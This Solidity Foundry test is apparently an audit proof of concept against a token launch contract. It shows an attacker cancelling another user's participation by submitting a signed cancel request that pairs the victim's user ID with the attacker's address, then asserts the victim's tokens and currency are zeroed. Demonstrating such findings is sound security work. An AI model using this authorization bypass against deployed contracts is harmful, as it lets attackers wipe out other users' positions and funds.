// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_378_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _victim(user1);

        _victimParticipate();

        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        bool ok = _bypass(
            "cancel other user's participation",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (req, sig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "victim participation not cancelled");
        assertEq(info.currencyAmount, 0, "victim currency not zeroed");
        assertEq(launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId), 0, "user tokens not removed");
    }

    function _victimParticipate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
